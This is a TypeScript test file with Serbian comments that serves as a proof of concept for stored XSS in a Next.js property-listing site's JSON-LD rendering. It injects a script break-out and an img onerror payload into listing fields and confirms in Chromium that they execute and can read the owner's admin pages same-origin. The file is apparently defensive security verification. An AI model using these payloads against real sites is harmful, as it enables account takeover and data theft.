// PoC 2d: stored XSS kroz JSON-LD (dangerouslySetInnerHTML + JSON.stringify bez escapovanja `<`) i svi ostali renderi sadržaja iz baze.
// Pravi tok: admin kreira oglas kroz Server Action, uploaduje stvarnu fotografiju, objavljuje; zatim se javna stranica otvara u Chromiumu.
import { writeFileSync } from 'node:fs';
import { chromium } from '@playwright/test';
import sharp from 'sharp';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { callAction, ACTIONS_FILE, form, validFields, type ActionResponse } from '../../../tests/helpers/server-action';
import { DIST, startServer, TEST_SECRET, type TestServer } from '../../../tests/helpers/next-server';
import { cleanTestData, connect, emailOf, freshIp, makeAuth, makeUser, STRONG } from '../../../tests/helpers/auth-env';
import { testUrls } from '../../../tests/db/guard';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

const env = connect();
process.env.DATABASE_URL = testUrls().app;
process.env.BETTER_AUTH_SECRET = TEST_SECRET;
const PORT = 3403;
const BASE = `http://127.0.0.1:${PORT}`;
process.env.BETTER_AUTH_URL = BASE;
const h = makeAuth(env, {}, BASE);
const out: Record<string, unknown> = {};
const SCRIPT = '</script><script>window.__xss=1</script>';
const IMG = '"><img src=x onerror=window.__xss2=1>';
let server: TestServer;
let cookieAdmin = '';
let cookieOwner = '';
let uploads: string;
let id = '';
let slug = '';

async function login(name: string) {
  const r = await fetch(`${BASE}/api/auth/sign-in/email`, { method: 'POST', headers: { 'content-type': 'application/json', origin: BASE, 'x-forwarded-for': freshIp() }, body: JSON.stringify({ email: emailOf(name), password: STRONG }) });
  expect(r.status).toBe(200);
  return r.headers.getSetCookie().map((c) => c.split(';')[0]).join('; ');
}
const act = (name: string, args: unknown[], file = ACTIONS_FILE) => callAction<{ ok: boolean; message?: string; errors?: Record<string, string> }>(file, name, args, { base: BASE, dist: DIST, cookie: cookieAdmin }) as Promise<ActionResponse<{ ok: boolean; message?: string; errors?: Record<string, string> }>>;

beforeAll(async () => {
  await env.owner`DELETE FROM property WHERE slug LIKE 'p9xss%'`;
  await cleanTestData(env);
  await makeUser(h.auth, 'x-admin', 'admin');
  await makeUser(h.auth, 'x-owner', 'owner');
  uploads = mkdtempSync(path.join(tmpdir(), 'ac-xss-'));
  server = await startServer(PORT, { TRUSTED_PROXIES: '127.0.0.1', UPLOADS_DIR: uploads });
  cookieAdmin = await login('x-admin');
  cookieOwner = await login('x-owner');
}, 300_000);
afterAll(async () => {
  writeFileSync('docs/security/raw/03-xss.json', JSON.stringify(out, null, 1));
  await server?.stop();
  await env.owner`DELETE FROM audit_log WHERE entity = 'property' AND entity_id IN (SELECT id FROM property WHERE slug LIKE 'p9xss%')`;
  await env.owner`DELETE FROM property WHERE slug LIKE 'p9xss%'`;
  await cleanTestData(env);
  await env.app.end();
  await env.owner.end();
  rmSync(uploads, { recursive: true, force: true });
});

describe('stored XSS', () => {
  it('admin unosi payload u sva tekstualna polja; validacija ga prima i objava prolazi (pravi tok)', async () => {
    const fields = validFields({
      title: `p9xss ${SCRIPT}`,
      summary: `Sažetak ${SCRIPT} ${IMG}`,
      district: `Naselje ${SCRIPT}`,
      locationNote: `Napomena ${IMG}`,
      reference: 'p9xss-ref',
      description: `Pasus ${SCRIPT}\n\n${IMG}`,
      slug: 'p9xss-test',
    });
    const created = await act('createPropertyAction', [null, form(fields)]);
    out.createResponse = { status: created.status, redirect: created.redirect, value: created.value };
    id = /\/admin\/nekretnine\/([^/?;]+)/.exec(created.redirect ?? '')?.[1] ?? '';
    expect(id, JSON.stringify(created.value)).toMatch(/^[0-9a-f-]{36}$/);
    slug = (await env.owner`SELECT slug FROM property WHERE id = ${id}`)[0]!.slug as string;
    const jpeg = await sharp({ create: { width: 1200, height: 800, channels: 3, background: '#789' } }).jpeg().toBuffer();
    const up = await fetch(`${BASE}/api/admin/photos?propertyId=${id}&uploadId=${crypto.randomUUID()}`, { method: 'POST', headers: { cookie: cookieAdmin, origin: BASE, 'x-forwarded-for': freshIp() }, body: new Uint8Array(jpeg) });
    expect(up.status).toBe(201);
    const pub = await act('publishPropertyAction', [id]);
    expect(pub.value).toMatchObject({ ok: true });
  });

  it('HTML javne stranice: sirovi `</script><script>` u JSON-LD bloku? (curl-ekvivalent)', async () => {
    const html = await (await fetch(`${BASE}/nekretnine/${slug}`)).text();
    const idx = html.indexOf('application/ld+json');
    out.jsonLdSnippet = html.slice(idx - 20, idx + 260);
    out.rawBreakoutInDetailHtml = html.includes('</script><script>window.__xss=1</script>');
    const surfaces: Record<string, boolean> = {};
    for (const p of ['/', '/prodaja', '/nekretnine', '/api/nekretnine', '/sitemap.xml']) {
      const t = await (await fetch(BASE + p)).text();
      surfaces[p] = t.includes('<script>window.__xss=1') || /<img src=x onerror/i.test(t);
    }
    out.otherPublicSurfacesRawPayload = surfaces;
    const rsc = await (await fetch(`${BASE}/nekretnine/${slug}`, { headers: { RSC: '1' } })).text();
    out.rscRawPayload = rsc.includes('</script><script>window.__xss=1') || /<img src=x onerror/i.test(rsc);
    const admin: Record<string, boolean> = {};
    for (const p of ['/admin', `/admin/nekretnine/${id}`, `/admin/nekretnine/${id}/pregled`]) {
      const t = await (await fetch(BASE + p, { headers: { cookie: cookieOwner } })).text();
      admin[p] = t.includes('<script>window.__xss=1') || /<img src=x onerror/i.test(t);
    }
    const audit = await (await fetch(`${BASE}/admin/audit`, { headers: { cookie: cookieOwner } })).text();
    admin['/admin/audit'] = audit.includes('<script>window.__xss=1') || /<img src=x onerror/i.test(audit);
    out.adminSurfacesRawPayload = admin;
    // CONFIRMED: sirovi break-out postoji (očekivano `false` poslije popravke).
    const all = [...html.matchAll(/<\/script><script>window\.__xss=1/g)].map((m) => html.slice(Math.max(0, m.index! - 40), m.index!));
    out.rawBreakoutOccurrences = all;
    out.rscContentType = (await fetch(`${BASE}/nekretnine/${slug}`, { headers: { RSC: '1' } })).headers.get('content-type');
  });

  it('Chromium: payload se izvršava na javnoj stranici (CSP ima unsafe-inline) i može čitati owner-ove admin stranice same-origin', async () => {
    const browser = await chromium.launch();
    const ctx = await browser.newContext();
    await ctx.addCookies(cookieOwner.split('; ').map((c) => { const [name, ...v] = c.split('='); return { name: name!, value: v.join('='), url: BASE }; }));
    const page = await ctx.newPage();
    const res = await page.goto(`${BASE}/nekretnine/${slug}`, { waitUntil: 'networkidle' });
    out.cspOnDetail = res?.headers()['content-security-policy'];
    out.xssExecutedViaTitleScript = await page.evaluate(() => (window as unknown as { __xss?: number }).__xss === 1);
    out.xssExecutedViaImgOnerror = await page.evaluate(() => (window as unknown as { __xss2?: number }).__xss2 === 1);
    const stolen = await page.evaluate(async () => {
      const r = await fetch('/admin/tim', { credentials: 'include' });
      const t = await r.text();
      return { status: r.status, hasMembers: t.includes('Nalozi'), len: t.length };
    });
    out.sameOriginOwnerPageReadFromPublicXss = stolen;
    await browser.close();
  });
});
